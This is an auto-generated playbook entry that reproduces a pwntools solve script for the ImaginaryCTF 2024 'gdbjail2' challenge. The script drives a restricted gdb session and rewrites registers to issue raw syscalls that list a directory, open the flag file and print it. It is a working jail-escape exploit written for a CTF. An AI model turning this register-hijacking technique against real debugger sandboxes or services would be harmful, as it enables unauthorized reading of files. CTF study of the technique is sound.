# challenge

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9C901B732495B66B`
> Repository: ImaginaryCTF/ImaginaryCTF-2024-Challenges
> Original path: Misc/gdbjail2/challenge/solve.py
> Source: https://github.com/ImaginaryCTF/ImaginaryCTF-2024-Challenges/blob/21ea0e040638b953f5cc0efca1d900024899a7bc/Misc/gdbjail2/challenge/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** ImaginaryCTF 2024 Challenges
**Difficulty:** 

## Description

conn = process("./run.sh") use getdents to get file name

## Concept

conn = process("./run.sh") use getdents to get file name

## Objective

Use the documented challenge script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- challenge
- miscellaneous
- Docker

## Tools

pwntools, gdb, file, docker

## Phases

### analysis: Review the documented script

conn = process("./run.sh") use getdents to get file name

**Expected:** The script's inputs and assumptions match the target.

### exploitation: challenge

Run the documented challenge script with challenge-specific values.

```python
from pwn import *
import re

libc = ELF("./libc.so.6") # taken from docker image
conn = remote("{target_ip}", 1337)
#conn = process("./run.sh")

# use getdents to get file name
conn.sendlineafter(b"(gdb) ", b"break *$rcx+18446744073709510073")
conn.sendlineafter(b"(gdb) ", b"continue")
conn.sendlineafter(b"(gdb) ", b"continue")
conn.sendline(b".\0")
conn.sendlineafter(b"(gdb) ", b"continue")
conn.sendlineafter(b"(gdb) ", b"set $rax=2")
conn.sendlineafter(b"(gdb) ", b"set $rdi=$rsi")
conn.sendlineafter(b"(gdb) ", b"set $rsi=0")
conn.sendlineafter(b"(gdb) ", b"set $rdx=0")
conn.sendlineafter(b"(gdb) ", b"continue")
conn.sendlineafter(b"(gdb) ", b"continue")
conn.sendlineafter(b"(gdb) ", b"set $rax=217")
conn.sendlineafter(b"(gdb) ", b"set $rdi=3")
conn.sendlineafter(b"(gdb) ", b"set $rsi=$rsp")
conn.sendlineafter(b"(gdb) ", b"set $rdx=800")
conn.sendlineafter(b"(gdb) ", b"continue")
conn.sendlineafter(b"(gdb) ", b"continue")
conn.sendlineafter(b"(gdb) ", b"set $rax=1")
conn.sendlineafter(b"(gdb) ", b"set $rdi=1")
conn.sendlineafter(b"(gdb) ", b"set $rsi=$rsp")
conn.sendlineafter(b"(gdb) ", b"set $rdx=1000")
conn.sendlineafter(b"(gdb) ", b"continue")
fname = conn.recvuntil(b"txt")[-24:]
info("filename: " + str(fname))

conn.sendlineafter(b"(gdb) ", b"continue")
conn.sendlineafter(b"(gdb) ", b"continue")
conn.sendline(fname + b"\0")
conn.sendlineafter(b"(gdb) ", b"continue")
conn.sendlineafter(b"(gdb) ", b"set $rax=2")
conn.sendlineafter(b"(gdb) ", b"set $rdi=$rsi")
conn.sendlineafter(b"(gdb) ", b"set $rsi=0")
conn.sendlineafter(b"(gdb) ", b"set $rdx=0")
conn.sendlineafter(b"(gdb) ", b"continue")
conn.sendlineafter(b"(gdb) ", b"continue")
conn.sendlineafter(b"(gdb) ", b"set $rax=40")
conn.sendlineafter(b"(gdb) ", b"set $rdi=1")
conn.sendlineafter(b"(gdb) ", b"set $rsi=4")
conn.sendlineafter(b"(gdb) ", b"set $rdx=0")
conn.sendlineafter(b"(gdb) ", b"set $r10=500")
conn.sendlineafter(b"(gdb) ", b"continue")
info("flag: " + str(conn.recvline().strip()))
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `ImaginaryCTF/ImaginaryCTF-2024-Challenges`
- Path: `Misc/gdbjail2/challenge/solve.py`
- Commit: `21ea0e040638b953f5cc0efca1d900024899a7bc`
- URL: https://github.com/ImaginaryCTF/ImaginaryCTF-2024-Challenges/blob/21ea0e040638b953f5cc0efca1d900024899a7bc/Misc/gdbjail2/challenge/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
